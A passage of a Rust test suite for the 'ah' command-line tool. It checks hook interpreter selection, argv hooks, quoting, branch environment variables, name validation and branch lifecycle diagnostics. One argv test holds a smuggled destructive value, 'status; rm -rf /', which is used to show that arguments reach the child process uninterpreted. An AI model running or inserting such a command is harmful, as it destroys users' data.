        let command = build_hook_command(&CommandHook::Shell(script.to_string()), &shell);

        append_test_log(
            &log,
            format!(
                "program={:?} args={:?}",
                command.get_program(),
                command.get_args().collect::<Vec<_>>()
            ),
        );
        assert_eq!(
            command.get_program(),
            std::ffi::OsStr::new("sh"),
            "a POSIX host must interpret hooks with `sh`, never with $SHELL; log={}",
            log.display()
        );
        assert_eq!(
            command.get_args().collect::<Vec<_>>(),
            vec![std::ffi::OsStr::new("-c"), std::ffi::OsStr::new(script)],
            "the script must be passed whole, after the interpreter's own flag; log={}",
            log.display()
        );
    }

    /// REGRESSION: on Windows the interpreter is `%ComSpec% /C`, not a bare
    /// `cmd`, and a configured interpreter replaces it.
    ///
    /// `cmd` (unqualified) is resolved through `PATH`, so a `cmd.exe` planted
    /// earlier on `PATH` would be preferred over the system one; `%ComSpec%` is
    /// the system's own absolute name for it.
    #[test]
    #[serial_test::parallel(env)]
    fn windows_hook_uses_com_spec_and_honours_configuration() {
        use ah_config_types::command_execution::CommandExecutionConfig;
        use ah_starting_point::ShellHost;

        let log = test_log("windows-hook-uses-com-spec");
        let _failure_log = FailureLog(&log);

        let shell = BuildShell::resolve_with_config(
            ShellHost::WINDOWS,
            &Default::default(),
            Some(std::ffi::OsStr::new(r"C:\Windows\System32\cmd.exe")),
        );
        let command = build_hook_command(&CommandHook::Shell("echo hi".to_string()), &shell);
        append_test_log(&log, format!("default_program={:?}", command.get_program()));
        assert_eq!(
            command.get_program(),
            std::ffi::OsStr::new(r"C:\Windows\System32\cmd.exe"),
            "the Windows default must come from %ComSpec%, not a bare `cmd`; log={}",
            log.display()
        );

        let configured = CommandExecutionConfig::from_root_entries(
            serde_json::json!({ "command-execution-shell-windows": ["bash", "-lc"] })
                .as_object()
                .expect("object")
                .clone(),
        )
        .expect("valid config");
        let shell = BuildShell::resolve_with_config(ShellHost::WINDOWS, &configured, None);
        let command = build_hook_command(&CommandHook::Shell("echo hi".to_string()), &shell);
        append_test_log(
            &log,
            format!("configured_program={:?}", command.get_program()),
        );
        assert_eq!(
            command.get_program(),
            std::ffi::OsStr::new("bash"),
            "`command-execution-shell-windows` must select the hook interpreter; log={}",
            log.display()
        );
    }

    /// The `Argv` form is spawned directly and must never acquire an
    /// interpreter, whatever is configured — that is the entire reason the form
    /// exists (no word splitting, no metacharacter interpretation).
    #[test]
    #[serial_test::parallel(env)]
    fn argv_hook_is_never_handed_to_an_interpreter() {
        use ah_config_types::command_execution::CommandExecutionConfig;
        use ah_starting_point::ShellHost;

        let log = test_log("argv-hook-bypasses-the-interpreter");
        let _failure_log = FailureLog(&log);

        let configured = CommandExecutionConfig::from_root_entries(
            serde_json::json!({ "command-execution-shell": ["bash", "-lc"] })
                .as_object()
                .expect("object")
                .clone(),
        )
        .expect("valid config");
        let shell = BuildShell::resolve_with_config(ShellHost::current(), &configured, None);
        let hook = CommandHook::Argv(vec!["git".to_string(), "status; rm -rf /".to_string()]);
        let command = build_hook_command(&hook, &shell);

        append_test_log(
            &log,
            format!(
                "program={:?} args={:?}",
                command.get_program(),
                command.get_args().collect::<Vec<_>>()
            ),
        );
        assert_eq!(
            command.get_program(),
            std::ffi::OsStr::new("git"),
            "argv hooks must spawn their own program; log={}",
            log.display()
        );
        assert_eq!(
            command.get_args().collect::<Vec<_>>(),
            vec![std::ffi::OsStr::new("status; rm -rf /")],
            "argv arguments must reach the child uninterpreted; log={}",
            log.display()
        );
    }

    /// REGRESSION (end to end): a hook whose command string quotes a path
    /// containing a space must actually work on the running host.
    ///
    /// This is the quote-corruption bug `ShellQuoting::CmdRaw` exists to
    /// prevent. `Command::arg` escapes an embedded `"` as `\"` per
    /// `CommandLineToArgvW`; `cmd.exe` does not use those rules and sees a
    /// literal backslash, so the old Windows branch turned
    /// `echo hi>"C:\dir with space\out.txt"` into a redirection target starting
    /// with `\` and failed with *"The filename, directory name, or volume label
    /// syntax is incorrect"*. Running the hook for real is the only way to
    /// catch that: the corruption happens when the command line is rendered at
    /// spawn time, not when the argument is stored.
    #[test]
    #[serial_test::parallel(env)]
    fn shell_hook_with_a_quoted_spaced_path_runs_on_this_host() {
        let log = test_log("shell-hook-quoted-spaced-path");
        let _failure_log = FailureLog(&log);

        let temp = tempfile::tempdir().expect("temp dir");
        // A space in the directory name is what forces the quoting.
        let dir = temp.path().join("dir with space");
        std::fs::create_dir_all(&dir).expect("create spaced dir");
        let out = dir.join("out.txt");

        // Each interpreter family gets its own idiomatic spelling; both quote a
        // path containing a space, which is the point under test.
        let script = if cfg!(windows) {
            format!("echo hook-ran>\"{}\"", out.display())
        } else {
            format!("echo hook-ran > \"{}\"", out.display())
        };
        append_test_log(&log, format!("script={script}"));

        let shell = crate::config::command_shell(&Default::default());
        append_test_log(&log, format!("shell={}", shell.describe()));

        let ctx = BranchContext::before_allocation("branch-quoting", None);
        run_branch_hook(
            "pre-create",
            &CommandHook::Shell(script),
            temp.path(),
            &ctx,
            &shell,
        )
        .unwrap_or_else(|error| {
            panic!(
                "hook must run under {}: {error:#}; log={}",
                shell.describe(),
                log.display()
            )
        });

        let contents = std::fs::read_to_string(&out).unwrap_or_else(|error| {
            panic!(
                "hook must have written {}: {error}; log={}",
                out.display(),
                log.display()
            )
        });
        append_test_log(&log, format!("contents={contents:?}"));
        assert!(
            contents.contains("hook-ran"),
            "hook output must reach the quoted path; got {contents:?}; log={}",
            log.display()
        );
    }

    /// The error for an interpreter that does not start hides no character.
    #[test]
    #[serial_test::parallel(env)]
    fn the_error_of_an_interpreter_hides_no_character() {
        use ah_config_types::command_execution::{CommandExecutionConfig, ShellSpec};
        let temp = tempfile::tempdir().expect("tempdir");
        let program = temp.path().join("none\u{202e}\u{1b}[2K");
        let argv = vec![program.to_string_lossy().into_owned(), "-c".to_string()];
        let shell = crate::config::command_shell(&CommandExecutionConfig::new(
            Some(ShellSpec::Argv(argv)),
            Default::default(),
        ));
        let hook = CommandHook::Shell("exit 0".to_string());
        let ctx = BranchContext::before_allocation("branch-error", None);
        let error = run_branch_hook("pre-create", &hook, temp.path(), &ctx, &shell)
            .expect_err("no such interpreter");
        // The context alone: the cause is the operating system's text.
        let error = error.to_string();
        assert!(error.contains(r"none\u202e\u001b[2K"), "{error:?}");
        let hidden = |ch: char| ch == '\u{202e}' || ch == '\u{1b}';
        assert!(!error.contains(hidden), "{error:?}");
    }

    /// The `AH_BRANCH_*` contract is exported to the hook regardless of which
    /// interpreter runs it — unifying the interpreter must not drop it.
    #[test]
    #[serial_test::parallel(env)]
    fn branch_environment_is_exported_to_hooks() {
        let log = test_log("branch-env-exported-to-hooks");
        let _failure_log = FailureLog(&log);

        let exec_path = PathBuf::from("/tmp/branch-exec");
        let ctx = BranchContext::at_provider_path(
            "branch-env",
            &exec_path,
            "agentharborfs",
            Some("task-7"),
        );
        let mut command = Command::new("true");
        apply_branch_env(&mut command, &ctx);

        let envs: std::collections::BTreeMap<_, _> = command
            .get_envs()
            .map(|(k, v)| {
                (
                    k.to_string_lossy().into_owned(),
                    v.map(|v| v.to_string_lossy().into_owned()),
                )
            })
            .collect();
        append_test_log(&log, format!("envs={envs:?}"));

        assert_eq!(
            envs.get("AH_BRANCH_ID"),
            Some(&Some("branch-env".to_string()))
        );
        assert_eq!(
            envs.get("AH_BRANCH_PROVIDER"),
            Some(&Some("agentharborfs".to_string()))
        );
        assert_eq!(
            envs.get("AH_BRANCH_TASK_ID"),
            Some(&Some("task-7".to_string()))
        );
        assert_eq!(
            envs.get("AH_BRANCH_EXEC_PATH"),
            Some(&Some(exec_path.to_string_lossy().into_owned())),
            "log={}",
            log.display()
        );
        // The spec names, which every reader should prefer.
        assert_eq!(
            envs.get("AH_BRANCH_PATH"),
            Some(&Some(exec_path.to_string_lossy().into_owned())),
            "the spec spelling must be exported alongside the alias; log={}",
            log.display()
        );
        assert_eq!(
            envs.get("AH_SNAPSHOT_PROVIDER"),
            Some(&Some("agentharborfs".to_string())),
            "log={}",
            log.display()
        );
        // An outer sandbox's workspace token must not be inherited into the branch.
        assert_eq!(
            envs.get("AH_SNAPSHOT_CLEANUP_TOKEN"),
            Some(&None),
            "log={}",
            log.display()
        );
    }

    // -----------------------------------------------------------------------
    // `ah branch exec` / `enter`: parsing, name rules, and resolution failures
    // -----------------------------------------------------------------------

    /// A whole `ah` command line, so the parsing cells assert what a user types
    /// rather than what a constructed struct contains.
    fn parse_branch(argv: &[&str]) -> std::result::Result<(bool, RestBranchArgs), clap::Error> {
        use clap::Parser;

        #[derive(Parser)]
        struct Harness {
            #[arg(long, global = true)]
            json: bool,
            #[command(subcommand)]
            command: Cmd,
        }
        #[derive(clap::Subcommand)]
        enum Cmd {
            Branch(RestBranchArgs),
        }

        let parsed = Harness::try_parse_from(argv)?;
        let Cmd::Branch(branch) = parsed.command;
        Ok((parsed.json, branch))
    }

    fn exec_args(branch: &RestBranchArgs) -> &BranchExecArgs {
        match branch.command.as_ref().expect("a subcommand") {
            RestBranchCommands::Exec(args) => args,
            other => panic!("expected `exec`, got {other:?}"),
        }
    }

    /// `--` is mandatory, and everything after it belongs to the command — which
    /// is the only way `ah`'s own global flags can stay out of `CMD`'s argv.
    #[test]
    #[serial_test::parallel(env)]
    fn branch_exec_requires_double_dash_and_a_command() {
        let log = test_log("branch-exec-requires-double-dash");
        let _failure_log = FailureLog(&log);

        let no_command = parse_branch(&["ah", "branch", "exec", "b"])
            .expect_err("`exec <BRANCH>` with no command must be a usage error");
        append_test_log(&log, format!("no_command={no_command}"));

        let no_dashes = parse_branch(&["ah", "branch", "exec", "b", "ls"])
            .expect_err("`exec <BRANCH> ls` must require the `--`");
        append_test_log(&log, format!("no_dashes={no_dashes}"));

        let (json, branch) =
            parse_branch(&["ah", "branch", "exec", "b", "--", "ls", "-la", "--json"])
                .expect("`exec b -- ls -la --json` must parse");
        let args = exec_args(&branch);
        append_test_log(&log, format!("json={json} command={:?}", args.command));
        assert_eq!(args.branch, "b");
        assert_eq!(
            args.command,
            vec![
                std::ffi::OsString::from("ls"),
                std::ffi::OsString::from("-la"),
                std::ffi::OsString::from("--json"),
            ],
            "flags after `--` belong to CMD; log={}",
            log.display()
        );
        assert!(
            !json,
            "`--json` after `--` must not be read as ah's own flag; log={}",
            log.display()
        );
    }

    /// `enter`'s command is optional (it defaults to `$SHELL`), and bare
    /// `ah branch` parses to no subcommand at all.
    #[test]
    #[serial_test::parallel(env)]
    fn branch_enter_command_is_optional_and_bare_branch_parses() {
        let log = test_log("branch-enter-command-optional");
        let _failure_log = FailureLog(&log);

        let (_, bare) = parse_branch(&["ah", "branch"]).expect("bare `ah branch` must parse");
        append_test_log(&log, format!("bare={:?}", bare.command));
        assert!(
            bare.command.is_none(),
            "bare `ah branch` must have no subcommand; log={}",
            log.display()
        );
        assert!(
            bare.runs_a_command(),
            "bare `ah branch` hands the terminal to a shell, so it must log to a file; log={}",
            log.display()
        );

        let (_, entered) = parse_branch(&["ah", "branch", "enter", "b"]).expect("`enter b` parses");
        match entered.command.as_ref().expect("a subcommand") {
            RestBranchCommands::Enter(args) => {
                assert_eq!(args.branch, "b");
                assert!(
                    args.command.is_empty(),
                    "no CMD means the default shell; log={}",
                    log.display()
                );
            }
            other => panic!("expected `enter`, got {other:?}"),
        }

        // A subcommand that does not hand over the terminal keeps logging to the
        // terminal.
        let (_, listed) = parse_branch(&["ah", "branch", "list"]).expect("`list` parses");
        assert!(!listed.runs_a_command(), "log={}", log.display());
    }

    /// The name rules exist so a recorded name is always reachable: an
    /// id-shaped name could never be resolved (ids match first), and a name with
    /// whitespace could not be typed or printed without quoting.
    #[test]
    #[serial_test::parallel(env)]
    fn branch_exec_names_are_validated() {
        let log = test_log("branch-exec-names-are-validated");
        let _failure_log = FailureLog(&log);

        for good in [
            "task-42",
            "my-feature",
            "a",
            &"x".repeat(MAX_BRANCH_NAME_LEN),
        ] {
            validate_branch_name(good).unwrap_or_else(|error| {
                panic!("`{good}` must be valid: {error}; log={}", log.display())
            });
        }

        let cases = [
            ("", "empty"),
            ("has space", "single word"),
            ("tab\there", "single word"),
            (
                "branch-00000000-0000-4000-8000-000000000000",
                "shape of a branch id",
            ),
            (&"x".repeat(MAX_BRANCH_NAME_LEN + 1), "the limit is"),
        ];
        for (bad, expected) in cases {
            let error = validate_branch_name(bad)
                .expect_err(&format!("`{bad}` must be refused"))
                .to_string();
            append_test_log(&log, format!("{bad:?} -> {error}"));
            assert!(
                error.contains(expected),
                "the refusal must explain the rule ({expected}), got {error}; log={}",
                log.display()
            );
        }

        // The id shape is exactly what `ah` mints, not anything starting with
        // `branch-`: a name like `branch-of-my-own` stays usable.
        assert!(looks_like_branch_id(
            "branch-00000000-0000-4000-8000-000000000000"
        ));
        assert!(!looks_like_branch_id("branch-of-my-own"));
        validate_branch_name("branch-of-my-own").expect("a non-uuid `branch-` name is fine");
    }

    /// `--branch-id` hands the allocator the id a caller already committed a
    /// record for (a session obligation, SS-1); only the shape `ah` mints is
    /// accepted, and without the flag a fresh id is minted.
    #[test]
    #[serial_test::parallel(env)]
    fn test_session_supervision_branch_id_for_create_accepts_only_minted_shape_ids() {
        let id = "branch-123e4567-e89b-12d3-a456-426614174000";
        assert_eq!(branch_id_for_create(Some(id)).unwrap(), id);
        assert!(branch_id_for_create(Some("branch-of-my-own")).is_err());
        assert!(branch_id_for_create(Some("")).is_err());
        let minted = branch_id_for_create(None).unwrap();
        assert!(looks_like_branch_id(&minted));
    }

    /// A `--branch-id` is honoured only for a branch an open session obligation
    /// names: an id nothing reserved is refused before anything is allocated.
    #[tokio::test]
    async fn test_session_supervision_branch_id_must_be_named_by_open_obligation() {
        let db = ah_local_db::Database::open_in_memory().await.expect("in-memory ledger");
        let error = ensure_open_obligation_names_branch(
            db.pool(),
            "branch-123e4567-e89b-12d3-a456-426614174000",
        )
        .await
        .expect_err("no obligation names the branch");
        assert!(error.to_string().contains("not named by an open session obligation"));
    }

    /// The launcher's ledger variable names a file; an empty value is refused
    /// instead of silently meaning the daemon's database.
    #[test]
    fn test_session_supervision_reservation_ledger_path_is_the_named_file_or_nothing() {
        assert_eq!(reservation_ledger_path(None).unwrap(), None);
        assert_eq!(
            reservation_ledger_path(Some("/srv/ah/rest.sqlite".into())).unwrap(),
            Some(PathBuf::from("/srv/ah/rest.sqlite"))
        );
        assert!(reservation_ledger_path(Some("".into())).is_err());
    }

    /// A catalog row keeps the launch cwd, but inherited sandbox identity must
    /// cover the complete workspace. Real directories exercise root detection.
    #[test]
    #[serial_test::parallel(env)]
    #[cfg(target_os = "linux")]
    fn w6g_member_branch_view_covers_workspace() {
        let artifacts = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../target/ah-w6f");
        std::fs::create_dir_all(&artifacts).unwrap();
        let fixture = tempfile::tempdir_in(&artifacts).unwrap();
        let source = fixture.path().join("ws");
        let clone = fixture.path().join("clone");
        std::fs::create_dir_all(source.join("x/sub")).unwrap();
        std::fs::create_dir_all(clone.join("x/sub")).unwrap();
        std::fs::write(source.join(".repro-workspace.toml"), "").unwrap();
        let source = source.canonicalize().unwrap();
        let clone = clone.canonicalize().unwrap();
        for provider in ["zfs", "btrfs", "git", "agentharborfs", "disable"] {
            let mut row = workspace("w6g", None);
            row.source_path = source.join("x/sub").to_str().unwrap().into();
            row.exec_path = clone.join("x/sub").to_str().unwrap().into();
            row.provider = provider.into();
            let branch = EnterableBranch {
                workspace: row,
                has_ledger_row: false,
            };
            let view = branch.view().unwrap();
            let log = artifacts.join(format!("w6g-view-{}.log", uuid::Uuid::new_v4()));
            std::fs::write(&log, format!("{view:?}\n")).unwrap();
            let native = matches!(provider, "zfs" | "btrfs");
            let visible_cwd = if provider == "git" {
                clone.join("x/sub")
            } else {
                source.join("x/sub")
            };
            assert_eq!(
                view.working_directory(&clone.join("x/sub")).unwrap(),
                visible_cwd
            );
            let error = view.working_directory(fixture.path()).unwrap_err().to_string();
            assert!(error.contains(&fixture.path().display().to_string()));
            assert!(error.contains(&view.provider_path().display().to_string()));
            assert_eq!(
                view.working_directory(view.provider_path()).unwrap().as_os_str(),
                view.visible_path().as_os_str(),
                "root cwd must preserve its spelling for PWD"
            );
            assert_eq!(
                view.provider_path(),
                if native {
                    clone.clone()
                } else {
                    clone.join("x/sub")
                },
                "log={}",
                log.display()
            );
            assert_eq!(
                view.visible_path(),
                if native { source.clone() } else { visible_cwd },
                "log={}",
                log.display()
            );
        }
    }

    /// Real filesystem and SQL catalog; only provider allocation is omitted.
    #[tokio::test]
    #[serial_test::parallel(env)]
    #[cfg(target_os = "linux")]
    async fn w6h_recorded_root_survives_source_changes() {
        let artifacts = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../target/ah-w6f");
        std::fs::create_dir_all(&artifacts).unwrap();
        let fixture = tempfile::tempdir_in(&artifacts).unwrap();
        let source = fixture.path().join("ws");
        let clone = fixture.path().join("clone");
        std::fs::create_dir_all(source.join("x/sub")).unwrap();
        std::fs::create_dir_all(clone.join("x/sub")).unwrap();
        std::fs::write(source.join(".repro-workspace.toml"), "").unwrap();
        let source = source.canonicalize().unwrap();
        let clone = clone.canonicalize().unwrap();
        let source_cwd = source.join("x/sub");
        let exec_cwd = clone.join("x/sub");
        let root = ah_core::repository_isolation::workspace_root(&source_cwd).unwrap();
        let db = ah_local_db::Database::open_in_memory().await.unwrap();
        let catalog = BranchWorkspaceStore::new(db.pool());
        catalog
            .record(&NewBranchWorkspace {
                branch_id: "w6h",
                name: None,
                exec_path: exec_cwd.to_str().unwrap(),
                source_path: source_cwd.to_str().unwrap(),
                workspace_root: root.to_str(),
                provider: "zfs",
                working_copy: "cow-overlay",
                cleanup_token: None,
                task_branch: None,
                parent_branch_id: None,
                created_by_session: None,
                interpose: None,
            })
            .await
            .unwrap();
        let log = artifacts.join(format!("w6h-recorded-{}.log", uuid::Uuid::new_v4()));
        std::fs::write(&log, "saved branch root\n").unwrap();
        for change in ["nearer marker", "removed cwd", "removed workspace"] {
            match change {
                "nearer marker" => {
                    std::fs::write(source.join("x/.repro-workspace.toml"), "").unwrap()
                }
                "removed cwd" => std::fs::remove_dir_all(&source_cwd).unwrap(),
                _ => std::fs::remove_dir_all(&source).unwrap(),
            }
            let row = catalog.get("w6h").await.unwrap().unwrap();
            assert_eq!(row.workspace_root.as_deref(), source.to_str());
            let view = EnterableBranch {
                workspace: row,
                has_ledger_row: false,
            }
            .view()
            .unwrap();
            append_test_log(&log, format!("{change}: {view:?}"));
            assert_eq!(view.provider_path(), clone, "{}", log.display());
            assert_eq!(
                view.visible_path(),
                if source.is_dir() { &source } else { &clone },
                "{}",
                log.display()
            );
            assert_eq!(
                view.working_directory(&exec_cwd).unwrap(),
                if source.is_dir() {
                    source_cwd.clone()
                } else {
                    exec_cwd.clone()
                },
                "{}",
                log.display()
            );
        }
    }

    #[test]
    #[serial_test::parallel(env)]
    #[cfg(target_os = "linux")]
    fn w6h_legacy_branch_with_missing_source_uses_clone() {
        let artifacts = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../target/ah-w6f");
        std::fs::create_dir_all(&artifacts).unwrap();
        let fixture = tempfile::tempdir_in(&artifacts).unwrap();
        let source = fixture.path().join("removed");
        let clone = fixture.path().join("clone");
        std::fs::create_dir_all(&clone).unwrap();
        let clone = clone.canonicalize().unwrap();
        let mut row = workspace("legacy", None);
        row.source_path = source.to_str().unwrap().into();
        row.exec_path = clone.to_str().unwrap().into();
        let branch = EnterableBranch {
            workspace: row,
            has_ledger_row: false,
        };
        let result = branch.view();
        let log = artifacts.join(format!("w6h-legacy-{}.log", uuid::Uuid::new_v4()));
        std::fs::write(&log, format!("{result:?}")).unwrap();
        let view = result.unwrap_or_else(|_| panic!("{}", log.display()));
        assert_eq!(view.provider_path(), clone);
        assert_eq!(view.working_directory(&clone).unwrap(), clone);
    }

    fn workspace(branch_id: &str, name: Option<&str>) -> BranchWorkspace {
        BranchWorkspace {
            branch_id: branch_id.to_string(),
            name: name.map(str::to_string),
            exec_path: "/tmp/ah-zfs-clones/clone/repo".to_string(),
            source_path: "/srv/repo".to_string(),
            workspace_root: None,
            provider: "zfs".to_string(),
            working_copy: "cow-overlay".to_string(),
            cleanup_token: Some("zfs:ah_1_2".to_string()),
            task_branch: None,
            created_at: "2026-09-30T00:00:00Z".to_string(),
            last_entered_at: None,
            deleted_at: None,
            parent_branch_id: None,
            created_by_session: None,
            binding: None,
            interpose_endpoint: None,
            interpose_branch_id: None,
        }
    }

    /// A record whose ZFS workspace is gone says so (the 2026-12-10 reaper
    /// destroyed live branches' clones and `ah branch list` went on listing
    /// them as if nothing had happened); one whose workspace exists, and one
    /// of another provider, say nothing more.
    #[test]
    #[serial_test::parallel(env)]
    fn a_branch_whose_zfs_workspace_is_gone_says_so() {
        let present = tempfile::tempdir().unwrap();
        let mut kept = workspace("branch-kept", None);
        kept.exec_path = present.path().display().to_string();
        assert!(!workspace_is_gone(&kept));
        assert!(!workspace_line(&kept).contains("is gone"));

        let destroyed = workspace("branch-destroyed", None);
        assert!(!Path::new(&destroyed.exec_path).exists());
        assert!(workspace_is_gone(&destroyed));
        assert!(
            workspace_line(&destroyed).contains("its workspace is not there"),
            "{}",
            workspace_line(&destroyed)
        );
        let json: serde_json::Map<String, serde_json::Value> =
            workspace_json_fields(Some(&destroyed))
                .into_iter()
                .map(|(k, v)| (k.into(), v))
                .collect();
        assert_eq!(json["workspace_gone"], serde_json::Value::Bool(true));

        let mut other = workspace("branch-git", None);
        other.provider = "git".to_string();
        assert!(!workspace_is_gone(&other), "only a ZFS clone is judged");
    }

    /// Resolving a name: exactly one live row is the answer, several is an
    /// ambiguity that names the ids, and a name whose only rows are tombstones
    /// reports the deletion rather than "unknown" — which is what tells a user
    /// their branch is gone instead of mistyped.
    #[test]
    #[serial_test::parallel(env)]
    fn branch_exec_name_resolution_reports_each_case() {
        let log = test_log("branch-exec-name-resolution");
        let _failure_log = FailureLog(&log);

        let one = pick_by_name(&[workspace("branch-a", Some("shared"))]).expect("one live row");
        assert_eq!(one.branch_id, "branch-a", "log={}", log.display());

        let mut first = workspace("branch-a", Some("shared"));
        let second = workspace("branch-b", Some("shared"));
        let ambiguous = pick_by_name(&[first.clone(), second])
            .expect_err("two live rows for one name must be ambiguous");
        let message = ambiguous.message("shared", None);
        append_test_log(&log, format!("ambiguous={message}"));
        assert!(
            message.contains("branch-a")
                && message.contains("branch-b")
                && message.contains("pass a branch id"),
            "the ambiguity must name the ids and the way out, got {message}; log={}",
            log.display()
        );

        first.deleted_at = Some("2026-09-30T12:00:00Z".to_string());
        let deleted =
            pick_by_name(&[first]).expect_err("a tombstoned name has no working copy to enter");
        let message = deleted.message("shared", None);
        append_test_log(&log, format!("deleted={message}"));
        assert!(
            message.contains("was deleted at 2026-09-30T12:00:00Z"),
            "a deleted branch must say when, got {message}; log={}",
            log.display()
        );

        let unknown = pick_by_name(&[]).expect_err("no rows at all is unknown");
        assert!(
            unknown.message("nope", None).contains("ah branch list"),
            "log={}",
            log.display()
        );
    }

    /// The unknown-branch diagnostic points at the surface that lists handles,
    /// and adds the remote hint only when a REST target is configured — because
    /// then `ah branch list` would have shown that server's branches, which is
    /// the confusion worth heading off.
    #[test]
    #[serial_test::parallel(env)]
    fn branch_exec_unknown_branch_names_the_listing() {
        let log = test_log("branch-exec-unknown-names-listing");
        let _failure_log = FailureLog(&log);

        let local = UnenterableBranch::Unknown { hint_remote: false }.message("b", None);
        let remote = UnenterableBranch::Unknown { hint_remote: true }.message("b", None);
        append_test_log(&log, format!("local={local}\nremote={remote}"));
        assert!(local.contains("no branch 'b'") && local.contains("ah branch list"));
        assert!(!local.contains("REST"), "log={}", log.display());
        assert!(
            remote.contains("REST target") && remote.contains("created on this host"),
            "log={}",
            log.display()
        );
    }

    /// Each lifecycle state a branch can be in produces its own diagnostic, in
    /// the order a user needs: deleted, being deleted, and fully reclaimed are
    /// three different situations with three different next steps.
    #[test]
    #[serial_test::parallel(env)]
    fn branch_exec_refuses_branches_by_lifecycle_state() {
        let log = test_log("branch-exec-refuses-by-lifecycle");
        let _failure_log = FailureLog(&log);

        let intent = |state: ResourceIntentState| ResourceIntent {
            id: "intent-1".to_string(),
            branch_id: "branch-a".to_string(),
            provider: LedgerProvider::Zfs,
            resource_kind: "workspace-closure".to_string(),
            planned_name: "tank/work-ah_branch_branch-a".to_string(),
            idempotency_token: "zfs-workspace:branch-a".to_string(),
            state,
            resource_identity: Some("tank/work-ah_branch_branch-a".to_string()),
            created_at: "2026-09-30T00:00:00Z".to_string(),
            last_seen: "2026-09-30T00:00:00Z".to_string(),
        };

        let mut tombstoned = workspace("branch-a", Some("gone"));
        tombstoned.deleted_at = Some("2026-09-30T12:00:00Z".to_string());
        let reason = unenterable_reason(&tombstoned, &[]).expect("a tombstone is unenterable");
        assert!(reason.message("gone", Some("gone (branch-a)")).contains("was deleted at"));

        let live = workspace("branch-a", Some("live"));
        let terminating = unenterable_reason(&live, &[intent(ResourceIntentState::Terminating)])
            .expect("a branch being deleted is unenterable")
            .message("live", Some("live (branch-a)"));
        append_test_log(&log, format!("terminating={terminating}"));
        assert!(
            terminating.contains("is being deleted")
                && terminating.contains("tank/work-ah_branch_branch-a")
                && terminating.contains("ah branch delete"),
            "log={}",
            log.display()
        );

        let reclaimed = unenterable_reason(&live, &[intent(ResourceIntentState::Terminated)])
            .expect("a fully reclaimed branch is unenterable")
            .message("live", Some("live (branch-a)"));
        append_test_log(&log, format!("reclaimed={reclaimed}"));
        assert!(
            reclaimed.contains("has been reclaimed") && reclaimed.contains("ah branch show"),
            "log={}",
            log.display()
        );

        // A running resource is not a reason to refuse anything.
        let mut usable = live.clone();
        usable.exec_path = std::env::temp_dir().to_string_lossy().to_string();
        usable.source_path = "/srv/repo".to_string();
        assert!(
            unenterable_reason(&usable, &[intent(ResourceIntentState::Running)]).is_none(),
            "a live branch with a running resource and a real directory must be enterable; log={}",
            log.display()
        );
    }

    /// A working copy that **is** the source path is isolated by interposing on
    /// processes, so a plain launcher would write into the source: it is refused.
    /// An in-place branch has the same paths by definition and is allowed.
    #[test]
    #[serial_test::parallel(env)]
    fn branch_exec_refuses_interposed_view_but_allows_in_place() {
        let log = test_log("branch-exec-refuses-interposed-view");
        let _failure_log = FailureLog(&log);
        let source = std::env::temp_dir().to_string_lossy().to_string();

        let mut interposed = workspace("branch-a", None);
        interposed.provider = "agentharborfs".to_string();
        interposed.working_copy = "cow-overlay".to_string();
        interposed.exec_path = source.clone();
        interposed.source_path = source.clone();
        let message = unenterable_reason(&interposed, &[])
            .expect("an interposing view is unenterable")
            .message("branch-a", Some("branch-a"));
        append_test_log(&log, format!("interposed={message}"));
        assert!(
            message.contains("process interposition")
                && message.contains("would modify the source")
                && message.contains("names no interpose binding"),
            "the refusal must explain the hazard and the alternative, got {message}; log={}",
            log.display()
        );

        let mut in_place = interposed.clone();
        in_place.working_copy = "in_place".to_string();
        assert!(
            unenterable_reason(&in_place, &[]).is_none(),
            "an in-place branch legitimately has exec_path == source_path; log={}",
            log.display()
        );
    }

    /// WA3b A6: on Windows, naming the interpose transport is refused with
    /// the approved message before anything is allocated (the call site
    /// checks it first); `auto`, the kernel transports and every other
    /// platform are untouched. The Windows end-to-end cell
    /// (`wa3b_windows_interpose_branch_create_fails_closed`) runs the CLI on a
    /// Windows host.
    #[test]
    fn wa3b_windows_interpose_create_is_refused_before_allocation() {
        let refusal =
            windows_interpose_refusal(Some(FsSnapshotsType::AgentHarborFsInterpose), true)
                .expect("Windows interpose is refused");
        assert_eq!(
            refusal,
            "AgentHarborFS interpose branches on Windows need a long-lived interpose daemon, \
             which is not available yet"
        );
        for other in [
            None,
            Some(FsSnapshotsType::Auto),
            Some(FsSnapshotsType::AgentHarborFs),
            Some(FsSnapshotsType::Git),
        ] {
            assert_eq!(
                windows_interpose_refusal(other, true),
                None,
                "{other:?} on Windows"
            );
        }
        assert_eq!(
            windows_interpose_refusal(Some(FsSnapshotsType::AgentHarborFsInterpose), false),
            None,
            "interpose elsewhere"
        );
    }

    /// WA3b F1: a branch record with an interpose binding and `exec_path` ≠
    /// `source_path` (the daemon's path-mirrored upper) is launched bound at
    /// the source path, never as a plain process in `exec_path`. Red before:
    /// interposition was inferred from `exec_path == source_path`, so this
    /// record was planned as a plain view of `exec_path`.
    #[test]
    #[serial_test::parallel(env)]
    fn f1_branch_exec_recognizes_a_store_backed_interpose_branch() {
        let dir = tempfile::tempdir().unwrap();
        let source = dir.path().join("ws");
        let upper = dir.path().join("upper");
        std::fs::create_dir_all(&source).unwrap();
        std::fs::create_dir_all(&upper).unwrap();
        let mut record = workspace("branch-i", None);
        record.provider = "agentharborfs".to_string();
        record.working_copy = "cow-overlay".to_string();
        record.source_path = source.to_string_lossy().into_owned();
        record.exec_path = upper.to_string_lossy().into_owned();
        record.binding = Some(ah_local_db::branch_workspaces::BINDING_INTERPOSE.to_string());
        record.interpose_endpoint = Some("/run/agentharborfs.sock".to_string());
        record.interpose_branch_id = Some("00000000000000a1".to_string());
        assert!(
            unenterable_reason(&record, &[]).is_none(),
            "a bound branch is enterable"
        );
        let branch = EnterableBranch {
            workspace: record.clone(),
            has_ledger_row: true,
        };
        let view = branch.view().unwrap();
        assert_eq!(
            view,
            BranchView::Interposed(crate::branch_context::InterposeView {
                source_path: source.clone(),
                upper_path: upper.clone(),
                endpoint: PathBuf::from("/run/agentharborfs.sock"),
                daemon_branch_id: "00000000000000a1".to_string(),
            })
        );
        assert_eq!(
            view.visible_path(),
            source.as_path(),
            "it runs at the source path"
        );
        assert_eq!(
            view.working_directory(&upper).unwrap(),
            source,
            "the recorded cwd maps to the source path"
        );
        // The same record without its binding is never entered as a
        // directory view of the upper either: it is planned from the paths,
        // and only a recorded binding makes it interposed.
